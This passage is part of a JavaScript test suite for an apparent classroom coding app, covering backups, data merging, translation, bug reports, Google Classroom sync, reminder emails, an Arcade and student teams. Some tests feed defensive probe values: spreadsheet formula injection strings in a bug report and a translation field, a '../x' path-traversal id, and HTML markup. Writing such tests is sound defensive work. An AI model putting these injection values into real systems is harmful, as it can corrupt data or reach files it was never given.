  // The board carries how many steps pass (it earns XP), held to a sane number.
  assert.equal(server.as(kids[1])('classBoard', cls.id).find((s) => s.works.length).works[0].checks_passed, 40);
  server.as(OWNER)('removeStudent', server.as(OWNER)('listStudents', cls.id)[0].id);
  assert.equal(server.as(kids[1])('classBoard', cls.id).length, 2);
});

test('reliability: the owner gets a daily backup and can make one', () => {
  const { server, teacher } = classOf();
  teacher('session');
  teacher('session');
  let info = teacher('dataInfo');
  assert.equal(info.backups.length, 1, 'one backup a day, not one a visit');
  assert.equal(info.students, 3);
  assert.equal(info.classes, 1);
  info = teacher('backupNow');
  assert.equal(info.backups.length, 2);
  const copy = server.books.get(info.backups[0].id);
  assert.equal(copy.getSheetByName('Students').getLastRow(), 4);
  // A backup that fails must never stop the teacher getting in.
  server.props.delete('LAST_BACKUP');
  server.current().copy = () => { throw new Error('Drive is full'); };
  assert.equal(teacher('session').role, 'teacher');
  // ...and the teacher is told why, and every copy is named as a backup.
  info = teacher('dataInfo');
  assert.match(info.backup_error.message, /Drive is full/);
  for (const b of info.backups) assert.match(server.books.get(b.id).getName(), /^Pixel Trail Backup \d{4}-\d{2}-\d{2}$/);
  assert.notEqual(info.backups[0].id, info.id, 'a backup is never the Sheet the app uses');
});

test('reliability: only the owner can see, move, or combine the data', () => {
  const { server, teacher, cls, kids } = classOf();
  server.current().getSheetByName('Teachers').appendRow(['co@school.test', 'Co Teacher', 'now']);
  const link = server.current().getUrl();
  for (const who of [kids[0], 'co@school.test', 'stranger@school.test']) {
    for (const [method, args] of [['dataInfo', []], ['backupNow', []], ['dataSwitch', [link]], ['dataCombine', [link, true]]]) {
      assert.equal(server.raw(who, method, args).ok, false, `${who} ${method}`);
    }
  }
  assert.equal(teacher('dataInfo').classes, 1);
  assert.equal(teacher('session').teacher.owner, true);
  assert.equal(server.as('co@school.test')('session').teacher.owner, false);
  assert.ok(cls.id);
});

test('reliability: switching checks the Sheet, and combining brings students back with the best of both', () => {
  const { server, teacher, cls, kids } = classOf();
  const old = server.current();
  const a = server.as(kids[0]);
  a('submitWork', 't1', { code: 'old t1 submitted', assets: {} });
  a('saveWork', 't2', { code: 'old t2', assets: {} });
  server.as(kids[1])('saveWork', 't1', { code: 'only in old', assets: {} });
  teacher('giveAward', teacher('listStudents', cls.id).find((s) => s.username === kids[0]).id, 'helper', 'well done');

  // Not Pixel Trail data: refused, and nothing changes.
  const junk = server.newBook('Budget');
  assert.match(server.raw(OWNER, 'dataSwitch', [junk.getUrl()]).error, /not Pixel Trail data/);
  assert.match(server.raw(OWNER, 'dataSwitch', ['hello']).error, /Paste the link/);
  assert.equal(server.current(), old);

  // The incident: the app ends up on an empty Sheet, and one student carries on there.
  const fresh = server.newBook('Pixel Trail Data');
  server.props.set('DATA_SHEET_ID', fresh.getId());
  server.clearCache();
  const again = teacher('createClass', 'Period 1');
  teacher('addStudents', again.id, [`Kid 0, ${kids[0]}`]);
  a('saveWork', 't1', { code: 'new t1 in progress', assets: {} });
  a('saveWork', 't3', { code: 'new t3', assets: {} });
  assert.equal(teacher('listStudents', again.id).length, 1);

  const plan = teacher('dataCombine', old.getUrl(), false);
  assert.deepEqual([plan.preview, plan.classes, plan.students, plan.same_students, plan.lessons, plan.better_lessons], [true, 0, 2, 1, 2, 1]);
  assert.equal(teacher('listStudents', again.id).length, 1, 'a preview changes nothing');
  const backups = teacher('dataInfo').backups.length;
  teacher('dataCombine', old.getUrl(), true);
  assert.equal(teacher('dataInfo').backups.length, backups + 1, 'backed up first');

  assert.equal(teacher('listClasses').length, 1, 'the class made again by hand is the same class');
  assert.equal(teacher('listStudents', again.id).length, 3);
  const mine = Object.fromEntries(a('myWorks').map((w) => [w.lesson_id, w]));
  assert.equal(mine.t1.code, 'old t1 submitted');
  assert.equal(mine.t1.status, 'submitted');
  assert.equal(mine.t2.code, 'old t2');
  assert.equal(mine.t3.code, 'new t3');
  assert.equal(server.as(kids[1])('myWorks')[0].code, 'only in old');
  assert.equal(teacher('classBoard', again.id).find((s) => s.display_name === 'Kid 0').awards.length, 1);

  // Twice changes nothing.
  const grid = JSON.stringify([...server.current().tabs].map(([n, t]) => [n, t.grid]));
  const second = teacher('dataCombine', old.getUrl(), true);
  assert.deepEqual([second.classes, second.students, second.lessons, second.better_lessons], [0, 0, 0, 0]);
  assert.equal(JSON.stringify([...server.current().tabs].map(([n, t]) => [n, t.grid])), grid);
  // And the old Sheet was only read.
  assert.equal(old.getSheetByName('Students').getLastRow(), 4);

  // Switching back to the old Sheet works, and is remembered in the history.
  assert.equal(teacher('dataSwitch', old.getUrl()).id, old.getId());
  assert.equal(server.current(), old);
  assert.ok(teacher('dataInfo').history.length >= 2);
});

test('translate: each sentence is translated once and then shared', () => {
  const { server, kids } = classOf();
  const a = server.as(kids[0]);
  const texts = ['Draw a circle.', 'Change <span id="m0" class="notranslate" translate="no">fill(255)</span> to red.'];
  assert.deepEqual(a('translate', 'pt-BR', texts), texts.map((t) => `[pt] ${t}`));
  assert.equal(server.translated.length, 2);
  // A classmate, and a new day with an empty cache, cost the translator nothing.
  assert.deepEqual(server.as(kids[1])('translate', 'pt-BR', [texts[1], 'Draw a circle.']), [`[pt] ${texts[1]}`, '[pt] Draw a circle.']);
  server.clearCache();
  assert.equal(server.as(OWNER)('translate', 'pt-BR', ['Draw a circle.'])[0], '[pt] Draw a circle.');
  assert.equal(server.translated.length, 2);
  assert.equal(server.sheets.get('Translations').getLastRow(), 3);
});

test('translate: limits, unknown languages, and a translator that is out of quota', () => {
  const { server, kids } = classOf();
  const a = server.as(kids[0]);
  assert.equal(server.raw(kids[0], 'translate', ['xx', ['hi']]).ok, false);
  assert.equal(server.raw(kids[0], 'translate', ['pt-BR', Array(41).fill('hi')]).ok, false);
  assert.equal(server.raw('stranger@school.test', 'translate', ['pt-BR', ['hi']]).ok, false);
  assert.deepEqual(a('translate', 'pt-BR', ['x'.repeat(1501), '=SUM(A1)']), [null, '[pt] =SUM(A1)']);
  server.fail.translate = true;
  assert.deepEqual(a('translate', 'pt-BR', ['New words here']), [null]);
  server.fail.translate = false;
  // Saving a translation must wait its turn like any write, but a busy lock doesn't lose the answer.
  server.fail.busyLock = true;
  assert.deepEqual(a('translate', 'pt-BR', ['Busy words']), ['[pt] Busy words']);
  server.fail.busyLock = false;
});

test('problem reports: anyone signed in can send one, and the right teacher sees it', () => {
  const { server, teacher, kids } = classOf();
  server.current().getSheetByName('Teachers').appendRow(['co@school.test', 'Co Teacher', 'now']);
  const co = server.as('co@school.test');
  const a = server.as(kids[0]);
  assert.equal(server.raw(kids[0], 'reportBug', ['   ', {}]).ok, false);
  assert.equal(server.raw('stranger@school.test', 'reportBug', ['hi', {}]).ok, false);
  a('reportBug', '=HYPERLINK("x") the Run button did nothing', { page: '/lesson/t3', lesson: 't3', step: '2', errors: ['boom'], secret: 'dropped', browser: 'x'.repeat(999) });
  co('reportBug', 'gradebook is blank', { page: '/class/abc' });
  const seen = teacher('bugReports');
  assert.equal(seen.length, 2);
  const kid = seen.find((b) => b.role === 'student');
  assert.equal(kid.note, '=HYPERLINK("x") the Run button did nothing');
  assert.equal(kid.class_name, 'Period 1');
  assert.deepEqual(kid.details.errors, ['boom']);
  assert.equal(kid.details.secret, undefined);
  assert.equal(kid.details.browser.length, 200);
  // Another teacher sees their own report, not this class's. Students can't read reports at all.
  assert.deepEqual(co('bugReports').map((b) => b.note), ['gradebook is blank']);
  assert.equal(server.raw(kids[1], 'bugReports', []).ok, false);
  assert.equal(server.raw('co@school.test', 'closeBug', [kid.id]).ok, false);
  assert.equal(teacher('closeBug', kid.id).length, 1);
  // A student can't flood the list.
  for (let i = 0; i < 4; i++) a('reportBug', `again ${i}`, {});
  assert.match(server.raw(kids[0], 'reportBug', ['one more', {}]).error, /few reports today/);
});

test('student view: a teacher can be a pretend student that no class ever sees', () => {
  const { server, teacher, cls, kids } = classOf();
  const s = teacher('previewStart');
  assert.equal(s.role, 'student');
  assert.equal(s.preview, true);
  assert.equal(s.class.world_mode, 'free');
  assert.equal(teacher('previewStart').student.id, s.student.id, 'the same pretend student each time');
  // They can do what a student does...
  teacher('asStudent', 'saveWork', ['t1', { code: 'teacher trying it', assets: {} }]);
  teacher('asStudent', 'updateProfile', [{ avatar: { hat: 'crown' } }]);
  assert.equal(teacher('asStudent', 'myWorks', [])[0].code, 'teacher trying it');
  assert.equal(teacher('asStudent', 'classBoard', [s.student.class_id]).length, 1);
  // ...and nothing a student can't.
  for (const [m, a] of [['listClasses', []], ['dataInfo', []], ['batch', [[['myWorks', []]]]], ['asStudent', ['myWorks', []]], ['classBoard', [cls.id]]]) {
    assert.equal(server.raw(OWNER, 'asStudent', [m, a]).ok, false, m);
  }
  // Students can't use it, and it never shows in the teacher's classes, rosters, or boards.
  assert.equal(server.raw(kids[0], 'previewStart', []).ok, false);
  assert.equal(server.raw(kids[0], 'asStudent', ['myWorks', []]).ok, false);
  assert.deepEqual(teacher('listClasses').map((c) => c.name), ['Period 1']);
  assert.equal(teacher('listStudents', cls.id).length, 3);
  assert.equal(teacher('classBoard', cls.id).length, 3);
  assert.equal(teacher('classWork', cls.id).length, 0);
  assert.equal(server.raw(kids[0], 'classBoard', [s.student.class_id]).ok, false);
  assert.equal(server.raw(OWNER, 'getClass', [s.student.class_id]).ok, false);
  // Its sign-in name is not an email address, so no Google account can ever be it.
  assert.doesNotMatch(s.student.username, /^[^:]+@/);
  // Starting over clears its work.
  assert.equal(teacher('previewReset').student.id, s.student.id);
  assert.equal(teacher('asStudent', 'myWorks', []).length, 0);
});

test('Classroom assignments: descriptions, the topic, and bringing old ones up to date', () => {
  const data = { courses: [{ id: 'c1', name: 'CS 7' }], rosters: { c1: [{ userId: 'g1', profile: { emailAddress: 'ava@school.test', name: { givenName: 'Ava', familyName: 'Lee' } } }] }, topicsAllowed: true };
  const server = createServer({ owner: OWNER, classroom: data });
  const t = server.as(OWNER);
  t('listClasses');
  server.sheets.get('Teachers').appendRow([OTHER, 'Other', '2026-01-01']);
  const [r] = t('importCourses', ['c1']);
  const long = `Pixel Trail · Base Camp · Lesson 1 of 15\n\nHello, Canvas\nDraw   a scene.\r\n\n\n\nStandards\n• 6-8.CT.d.6: Use an iterative approach <b>bold</b>\n${'x'.repeat(9000)}`;
  const first = t('createAssignments', r.class_id, [{ key: 'L1', ids: ['t1'], title: 'Hello, Canvas', points: 100, description: long }], {});
  assert.equal(first.created, 1);
  assert.equal(first.topic, true);
  const work = data.created[0];
  // Line breaks survive, so the description reads as written. Markup and runs of blank lines don't.
  assert.ok(work.description.startsWith('Pixel Trail · Base Camp · Lesson 1 of 15\n\nHello, Canvas\nDraw a scene.\n\nStandards\n• 6-8.CT.d.6: Use an iterative approach bbold/b'));
  assert.equal(work.description.length, 8000);
  assert.ok(!/[<>\r]/.test(work.description));
  // One "Pixel Trail" topic per course, made once and reused.
  assert.equal(work.topicId, 'topic-1');
  t('createAssignments', r.class_id, [{ key: 'L2', ids: ['t3'], title: 'It Moves!', points: 100, description: 'Second.' }], {});
  assert.equal(data.created[1].topicId, 'topic-1');
  assert.deepEqual(data.topics.c1.map((x) => x.name), ['Pixel Trail']);
  // The teacher's unit name is the topic. It is cleaned, reused when it exists, and reported back.
  const unit = t('createAssignments', r.class_id, [{ key: 'L3', ids: ['t4'], title: 'Game Design: Puppet Master', points: 100, description: 'Third.' }], { unit: '  Game <b>Design</b> Unit 2  ' });
  assert.equal(unit.unit, 'Game bDesign/b Unit 2');
  assert.equal(data.created[2].topicId, 'topic-2');
  t('createAssignments', r.class_id, [{ key: 'L4', ids: ['t5'], title: 'x', points: 100, description: 'Fourth.' }], { unit: 'Game bDesign/b Unit 2' });
  assert.equal(data.created[3].topicId, 'topic-2');
  assert.deepEqual(data.topics.c1.map((x) => x.name), ['Pixel Trail', 'Game bDesign/b Unit 2']);
  assert.equal(t('createAssignments', r.class_id, [{ key: 'L5', ids: ['t6'], title: 'y', points: 100, description: 'Fifth.' }], { unit: '   ' }).unit, 'Pixel Trail');

  // Updating: owner only, only assignments this app made, and only the description changes.
  const fresh = [{ key: 'L1', ids: ['t1'], description: 'New words\nabout the trail.' }, { key: 'L9', ids: ['c1'], description: 'Never made.' }, { key: 'L2', ids: ['t3'], description: '   ' }];
  for (const who of ['ava@school.test', OTHER]) assert.equal(server.raw(who, 'updateAssignments', [r.class_id, fresh]).ok, false, who);
  assert.equal(server.raw(OWNER, 'updateAssignments', [r.class_id, [{ key: 'bad', ids: ['t1'], description: 'x' }]]).ok, false);
  const before = { ...data.created[0] };
  const up = t('updateAssignments', r.class_id, fresh);
  assert.equal(up.updated, 1);
  assert.equal(up.skipped.length, 1, 'one was never made in Classroom');
  assert.equal(up.failed.length, 1, 'an empty description is not written over a real one');
  assert.equal(data.created[0].description, 'New words\nabout the trail.');
  assert.equal(data.created[1].description, 'Second.');
  for (const f of ['title', 'maxPoints', 'state', 'topicId', 'id']) assert.equal(data.created[0][f], before[f], `${f} was not touched`);
  // If Classroom refuses one, the rest still go through and the refusal is reported.
  data.created[1].courseId = 'somewhere-else';
  const partly = t('updateAssignments', r.class_id, [{ key: 'L2', ids: ['t3'], description: 'x' }, { key: 'L1', ids: ['t1'], description: 'Again.' }]);
  assert.equal(partly.updated, 1);
  assert.match(partly.failed[0], /It Moves!/);
  // Each assignment can be given its own points and due date after it is made.
  const dueBefore = t('classDue', r.class_id).L1;
  const own = t('updateAssignments', r.class_id, [{ key: 'L1', ids: ['t1'], points: 25, due: '2030-05-01' }]);
  assert.notEqual(dueBefore, '2030-05-01');
  assert.equal(t('classDue', r.class_id).L1, '2030-05-01', 'a changed date is not hidden by the remembered one');
  assert.equal(own.updated, 1);
  assert.equal(data.created[0].maxPoints, 25);
  assert.equal(data.created[0].description, 'Again.', 'the description was left alone');
  assert.ok(data.created[0].dueDate && data.created[0].dueDate.year === 2030);
  const after = t('gradeSyncStatus', r.class_id, [{ key: 'L1', ids: ['t1'] }]).items[0];
  assert.equal(after.points, 25);
  // The grade category is Classroom's own to set. It is read and passed on, so the teacher can be shown which to change.
  assert.equal(after.category, '');
  data.created[0].gradeCategory = { id: 'g1', name: 'Classwork' };
  assert.equal(t('gradeSyncStatus', r.class_id, [{ key: 'L1', ids: ['t1'] }]).items[0].category, 'Classwork');
  // Classroom refuses a due date that has passed. The date is kept here, the rest of the change still
  // goes to Classroom, and a later read of Classroom does not put its own date back over it.
  const past = t('updateAssignments', r.class_id, [{ key: 'L1', ids: ['t1'], points: 30, due: '2020-01-06' }]);
  assert.equal(past.updated, 1);
  assert.deepEqual(past.failed, []);
  assert.equal(past.app_only.length, 1);
  assert.equal(data.created[0].maxPoints, 30, 'the points still reached Classroom');
  assert.equal(data.created[0].dueDate.year, 2030, 'Classroom keeps the date it had');
  assert.equal(t('classDue', r.class_id).L1, '2020-01-06');
  t('gradeSyncStatus', r.class_id, [{ key: 'L1', ids: ['t1'] }]);
  assert.equal(t('classDue', r.class_id).L1, '2020-01-06', 'reading Classroom again leaves it');
  // A date ahead goes to Classroom again and Classroom's date is followed from then on.
  assert.deepEqual(t('updateAssignments', r.class_id, [{ key: 'L1', ids: ['t1'], points: 25, due: '2030-05-01' }]).app_only, []);
  assert.equal(t('classDue', r.class_id).L1, '2030-05-01');
  assert.equal(after.due, '2030-05-01');
  assert.equal(t('updateAssignments', r.class_id, [{ key: 'L1', ids: ['t1'], points: 0 }]).failed.length, 1, 'points must be 1 to 1000');
  assert.equal(t('updateAssignments', r.class_id, [{ key: 'L1', ids: ['t1'], due: 'soon' }]).failed.length, 1);
  // Existing assignments can be filed under a unit of the teacher's own name, and renamed with a prefix.
  const filed = t('updateAssignments', r.class_id, [{ key: 'L1', ids: ['t1'], title: 'Unit 3: Hello, Canvas' }], { unit: 'Unit 3 <Games>' });
  assert.equal(filed.updated, 1);
  assert.equal(filed.topic, true);
  assert.equal(filed.unit, 'Unit 3 Games');
  assert.equal(data.topics.c1.at(-1).name, 'Unit 3 Games');
  assert.equal(data.created[0].topicId, data.topics.c1.at(-1).topicId);
  assert.equal(data.created[0].title, 'Unit 3: Hello, Canvas');
  assert.equal(data.created[0].maxPoints, 25, 'points were left alone');
  assert.equal(t('gradeSyncStatus', r.class_id, [{ key: 'L1', ids: ['t1'] }]).items[0].title, 'Unit 3: Hello, Canvas');
  // When Classroom will not make the unit, the teacher is told why and nothing else is lost.
  data.topicsAllowed = false;
  const refused = t('updateAssignments', r.class_id, [{ key: 'L1', ids: ['t1'], title: 'Again' }], { unit: 'Unit 4' });
  assert.equal(refused.topic, false);
  assert.match(refused.topic_error, /insufficient/);
  assert.equal(refused.updated, 1, 'the rename still went through');
});

test('an assignment deleted in Classroom can be posted again', () => {
  const data = { courses: [{ id: 'c1', name: 'CS 7' }], rosters: { c1: [] }, topicsAllowed: true };
  const server = createServer({ owner: OWNER, classroom: data });
  const t = server.as(OWNER);
  t('listClasses');
  const [r] = t('importCourses', ['c1']);
  const slots = [{ key: 'L1', ids: ['t1'] }, { key: 'L2', ids: ['t3'] }];
  t('createAssignments', r.class_id, [{ ...slots[0], title: 'One', points: 12, due: '2030-01-10' }, { ...slots[1], title: 'Two', points: 12 }], {});
  let st = t('gradeSyncStatus', r.class_id, slots);
  assert.deepEqual(st.items.map((i) => i.synced), [true, true]);
  assert.deepEqual(st.removed, []);
  // Classroom cannot be reached: nothing is forgotten.
  data.listFails = true;
  data.created[0].deleted = true;
  st = t('gradeSyncStatus', r.class_id, slots);
  assert.deepEqual(st.items.map((i) => i.synced), [true, true], 'a failed request is not a deleted assignment');
  // The teacher deleted one in Classroom: it is forgotten, named, and can be made again.
  data.listFails = false;
  st = t('gradeSyncStatus', r.class_id, slots);
  assert.deepEqual(st.items.map((i) => i.synced), [false, true]);
  assert.deepEqual(st.removed, ['One']);
  assert.deepEqual(t('gradeSyncStatus', r.class_id, slots).removed, [], 'reported once');
  const again = t('createAssignments', r.class_id, [{ ...slots[0], title: 'One again', points: 12, due: '2030-02-01' }], {});
  assert.equal(again.created, 1);
  assert.equal(t('gradeSyncStatus', r.class_id, slots).items[0].due, '2030-02-01');
});

test('the app asks for the Classroom topics permission, so units can be made', async () => {
  const { readFileSync } = await import('node:fs');
  const manifest = JSON.parse(readFileSync(new URL('../gas/appsscript.json', import.meta.url), 'utf8'));
  assert.ok(manifest.oauthScopes.includes('https://www.googleapis.com/auth/classroom.topics'));
});

test('syncRosters adds new Classroom students to imported classes and removes nobody', () => {
  const data = classroomData();
  const server = createServer({ owner: OWNER, classroom: data });
  const t = server.as(OWNER);
  const [first] = t('importCourses', ['c1']);
  const byHand = t('createClass', 'By hand');
  data.rosters.c1 = data.rosters.c1.filter((p) => p.userId !== 'g3').concat(person('g9', 'New Kid', 'new@school.test'));
  const out = t('syncRosters');
  const linked = out.find((r) => r.class_id === first.class_id);
  assert.equal(linked.added, 1);
  assert.equal(linked.gone, 1);
  assert.equal(linked.gone_names.length, 1);
  assert.equal(out.find((r) => r.class_id === byHand.id).linked, false);
  assert.equal(t('listStudents', first.class_id).length, 4);
  assert.equal(t('syncRosters', first.class_id)[0].added, 0);
  assert.throws(() => t('syncRosters', 'nope'), /not your class/);
  server.sheets.get('Teachers').appendRow([OTHER, 'Other', '2026-01-01']);
  denied(() => server.as(OTHER)('syncRosters'));
});

test('syncRosters moves a student who left one course for another, with their work', () => {
  const data = classroomData();
  const server = createServer({ owner: OWNER, classroom: data });
  const t = server.as(OWNER);
  const [one] = t('importCourses', ['c1']);
  const [two] = t('importCourses', ['c2']);
  const mover = data.rosters.c1[0];
  const email = mover.profile.emailAddress;
  const student = server.as(email);
  student('saveWork', 't1', { code: 'let kept = 1;', assets: {} });
  const id = t('listStudents', one.class_id).find((s) => s.display_name === 'Ava L').id;
  // Still in both courses: reported, not moved.
  data.rosters.c2 = data.rosters.c2.concat(mover);
  let out = t('syncRosters');
  assert.equal(out.find((r) => r.class_id === two.class_id).moved.length, 0);
  assert.ok(t('listStudents', one.class_id).some((s) => s.id === id));
  // Left the first course: moved, same student row, work still theirs.
  data.rosters.c1 = data.rosters.c1.filter((p) => p.userId !== mover.userId);
  out = t('syncRosters');
  const to = out.find((r) => r.class_id === two.class_id);
  assert.equal(to.moved.length, 1);
  assert.equal(out.find((r) => r.class_id === one.class_id).gone, 0);
  assert.ok(t('listStudents', two.class_id).some((s) => s.id === id));
  assert.ok(!t('listStudents', one.class_id).some((s) => s.id === id));
  assert.equal(student('myWorks', ['t1']).find((w) => w.lesson_id === 't1').code, 'let kept = 1;');
  assert.equal(server.as(email)('session').class.id, two.class_id);
  // Syncing again changes nothing.
  assert.equal(t('syncRosters').find((r) => r.class_id === two.class_id).moved.length, 0);
});

test('Peak Hopper shares the play time and keeps its own best, apart from Trail Quest', () => {
  const { teacher, bea, cls } = setup();
  teacher('setWorld', cls.id, { mode: 'earned', mins: 2 });
  bea('worldEnter');
  // The browser can't claim a level or a score the run's time did not allow.
  const after = bea('worldRun', { game: 'hop', seconds: 5, level: 80, score: 999999 });
  assert.deepEqual(after.hop, { level: 2, score: 100 + 5 * 60 });
  assert.equal(after.runs, 0, 'a platformer run is not a Trail Quest run');
  assert.equal(after.best, 0);
  assert.equal(after.board.length, 0);
  assert.equal(after.hop_board.length, 1);
  assert.equal(after.hop_board[0].level, 2);
  assert.ok(after.seconds_left >= 113 && after.seconds_left <= 120);
  denied(() => bea('worldRun', { game: 'hop', seconds: 1, level: 1 }), 'a run can only be reported once');
  // A worse run never lowers the best, and a Trail Quest run leaves it alone.
  bea('worldEnter');
  assert.deepEqual(bea('worldRun', { game: 'hop', seconds: 1, level: 1, score: 10 }).hop, { level: 2, score: 400 });
  bea('worldEnter');
  const quest = bea('worldRun', { seconds: 2, coins: 30 });
  assert.equal(quest.runs, 1);
  assert.deepEqual(quest.hop, { level: 2, score: 400 });
});

test('reminders go only to students past due, once a day, and only the owner can send them', () => {
  const { server, t, cid } = classroomSetup();
  const L1 = { key: 'L1', ids: ['t1'] };
  const L2 = { key: 'L2', ids: ['t3'] };
  t('createAssignments', cid, [{ ...L1, title: 'Hello, Canvas', points: 12, due: '2020-01-15' }, { ...L2, title: 'It Moves!', points: 12, due: '2099-01-15' }], {});
  const ava = server.as('ava@school.test');
  ava('submitWork', 't1', { code: 'x', assets: {} });
  server.as('ben@school.test')('saveWork', 't1', { code: 'x', assets: {} });

  // Ava handed it in. Ben only saved, and Cy never opened it. The lesson due in 2099 is not late.
  const list = t('overdueList', cid, [L1, L2]);
  assert.deepEqual(list.students.map((s) => s.display_name), ['Ben T', 'Cy']);
  assert.deepEqual(list.students[0].lessons, [{ key: 'L1', title: 'Hello, Canvas', due: '2020-01-15' }]);
  // The teacher is shown each email exactly as it will be sent, before anything goes.
  assert.equal(list.students[0].to, 'ben@school.test');
  assert.match(list.students[0].subject, /an assignment is past due/);
  assert.match(list.students[0].body, /^Hi Ben,/);
  assert.match(list.students[0].body, /- Hello, Canvas \(was due 2020-01-15\)/);
  // Addresses are shown so the teacher can see where each email goes: their own students', and only to the owner.
  assert.deepEqual(list.students.map((x) => x.to), ['ben@school.test', 'cy@school.test']);
  denied(() => server.as(OTHER)('overdueList', cid, [L1]));
  denied(() => ava('overdueList', cid, [L1]));
  denied(() => server.as(OTHER)('sendOverdue', cid, [L1], list.students.map((s) => s.id)));

  // Only the students chosen are mailed, each about their own work, and never one who is not late.
  const before = server.mail.length;
  const all = t('listStudents', cid);
  const out = t('sendOverdue', cid, [L1, L2], [list.students[0].id, all.find((s) => s.display_name === 'Ava L').id], 'See me at lunch.\n<b>x</b>');
  assert.equal(out.sent, 1);
  const sent = server.mail.slice(before);
  assert.equal(sent.length, 1);
  assert.equal(sent[0].to, 'ben@school.test');
  assert.match(sent[0].body, /Hi Ben,[\s\S]*Hello, Canvas \(was due 2020-01-15\)[\s\S]*See me at lunch\./);
  assert.ok(!sent[0].body.includes('It Moves!') && !sent[0].body.includes('Cy'));

  // A second press the same day sends nothing more to Ben.
  const again = t('sendOverdue', cid, [L1], list.students.map((s) => s.id));
  assert.equal(again.sent, 1, 'Cy had not been mailed yet');
  assert.ok(again.skipped.some((x) => /Ben T: already reminded today/.test(x)));
  assert.equal(t('overdueList', cid, [L1]).students.every((s) => s.mailed_today), true);
  assert.equal(server.mail.length, before + 2);
});

test('supported mode is the teacher\'s to set and never reaches classmates', () => {
  const { teacher, ari, bea, cls, ids } = setup();
  assert.equal(ari('session').student.extras.support, false);
  denied(() => ari('setStudentExtras', ids[ARI], { support: true }));
  assert.equal(teacher('setStudentExtras', ids[ARI], { support: true }).support, true);
  assert.equal(ari('session').student.extras.support, true);
  assert.ok(!JSON.stringify(bea('classBoard', cls.id)).includes('support'));
  assert.equal(teacher('setStudentExtras', ids[ARI], { display: { tiles: true, nope: 1 } }).display.tiles, true);
});

test('the Arcade spans one teacher\'s classes, hides code until a game is played, and counts each like once', () => {
  const { server, teacher, other, ari, bea, zed, cls, clsB } = setup();
  ari('saveWork', 't1', { code: 'let secret = 1;', assets: {} });
  ari('setShared', 't1', true);
  const all = bea('arcadeAll');
  assert.equal(all.my_class, cls.id);
  assert.ok(all.classes.some((c) => c.id === cls.id) && !all.classes.some((c) => c.id === clsB.id), 'only this teacher\'s classes');
  const game = all.games.find((g) => g.student.display_name.startsWith('Ari'));
  assert.ok(game && game.likes === 0 && !game.mine && all.champion === '');
  assert.ok(!JSON.stringify(all).includes('secret') && !JSON.stringify(all).includes('@'), 'the list has no code and no emails');
  assert.equal(bea('arcadeGame', game.id).code, 'let secret = 1;');

  // Another teacher's class cannot see, play or like it. The owner cannot like their own.
  assert.ok(!zed('arcadeAll').games.some((g) => g.id === game.id));
  denied(() => zed('arcadeGame', game.id));
  denied(() => zed('likeGame', game.id, true));
  denied(() => ari('likeGame', game.id, true));
  denied(() => teacher('likeGame', game.id, true));
  assert.ok(!other('arcadeAll').games.some((g) => g.id === game.id));

  // A like counts once however often it is pressed, and can be taken back.
  bea('likeGame', game.id, true);
  bea('likeGame', game.id, true);
  let after = bea('arcadeAll').games.find((g) => g.id === game.id);
  assert.deepEqual([after.likes, after.liked], [1, true]);
  assert.equal(server.sheets.get('ArcadeVotes').grid.length, 2, 'one header and one like');
  bea('likeGame', game.id, false);
  after = bea('arcadeAll').games.find((g) => g.id === game.id);
  assert.deepEqual([after.likes, after.liked], [0, false]);
  assert.equal(ari('arcadeAll').games.find((g) => g.id === game.id).mine, true);

  // Unshared games leave the Arcade and can no longer be opened.
  ari('setShared', 't1', false);
  assert.ok(!bea('arcadeAll').games.some((g) => g.id === game.id));
  denied(() => bea('arcadeGame', game.id));
});

test('the most-liked game makes its maker a champion, who keeps the badge for good', () => {
  const { server, teacher, ari, bea, cls } = setup();
  ari('saveWork', 't1', { code: 'a', assets: {} });
  ari('setShared', 't1', true);
  bea('saveWork', 't3', { code: 'b', assets: {} });
  bea('setShared', 't3', true);
  const games = teacher('arcadeAll').games;
  const mine = (who) => games.find((g) => g.student.display_name.startsWith(who)).id;
  // Likes written straight into the Sheet, as if from classmates.
  const votes = server.sheets.get('ArcadeVotes');
  const like = (voter, id) => votes.appendRow([voter, id, '5', '2026-12-01T00:00:00Z']);
  like('v1', mine('Ari')); like('v2', mine('Ari'));
  assert.equal(teacher('arcadeAll').champion, '', 'two likes are not enough');
  like('v3', mine('Ari'));
  const now = teacher('arcadeAll');
  assert.equal(now.champion, mine('Ari'));
  assert.equal(now.class_champions[cls.id], mine('Ari'));
  const badges = () => ari('classBoard', cls.id).find((s) => s.display_name.startsWith('Ari')).awards.map((a) => a.badge_id).sort();
  assert.deepEqual(badges(), ['arcade-champ', 'class-champ']);
  teacher('arcadeAll');
  assert.equal(server.sheets.get('Awards').grid.length, 3, 'opening the Arcade again awards nothing twice');

  // Bea's game passes it. Bea is champion now, and Ari keeps the badges already earned.
  ['v1', 'v2', 'v3', 'v4'].forEach((v) => like(v, mine('Bea')));
  assert.equal(bea('arcadeAll').champion, mine('Bea'));
  assert.deepEqual(badges(), ['arcade-champ', 'class-champ']);
  assert.equal(server.sheets.get('Awards').grid.length, 5);
});

test('teams students pick: ask and accept, classmates only, three at most, and a team of one ends', () => {
  const { server, teacher, ari, bea, zed, cls, clsB, ids, other } = setup();
  teacher('addStudents', cls.id, ['Cam R, cam@school.test', 'Dee L, dee@school.test']);
  const all = Object.fromEntries(teacher('listStudents', cls.id).map((s) => [s.display_name, s.id]));
  const zedId = other('listStudents', clsB.id)[0].id;
  const cam = server.as('cam@school.test');
  const dee = server.as('dee@school.test');
  const crewOf = (name) => (teacher('classBoard', cls.id).find((s) => s.display_name === name) || {}).crew;
  denied(() => ari('askCrew', 't3', zedId));
  denied(() => zed('askCrew', 't3', ids[ARI]));
  denied(() => ari('askCrew', 't3', ids[ARI]));
  denied(() => ari('askCrew', '../x', ids[BEA]));
  denied(() => teacher('askCrew', 't3', ids[BEA]));
  // Asking puts nobody on a team: the classmate has to say yes.
  assert.deepEqual(bea('myCrew'), { crew_id: '', lesson_id: '', ask: null, asked: [], share: null, shared: false });
  assert.deepEqual(ari('askCrew', 't3', ids[BEA]), { asked: true });
  assert.equal(crewOf('Bea T'), null);
  assert.deepEqual(bea('myCrew').ask, { from: ids[ARI], name: 'Ari M', lesson_id: 't3' });
  assert.deepEqual(ari('myCrew').asked, [ids[BEA]]);
  // One invitation at a time, and saying no leaves both alone.
  denied(() => cam('askCrew', 't3', ids[BEA]));
  assert.deepEqual(bea('answerCrew', false), { joined: false });
  assert.equal(crewOf('Ari M'), null);
  assert.equal(bea('myCrew').ask, null);
  assert.deepEqual(ari('myCrew').asked, []);
  assert.deepEqual(bea('answerCrew', true), { joined: false }, 'nothing to say yes to');
  // Yes makes the team.
  ari('askCrew', 't3', ids[BEA]);
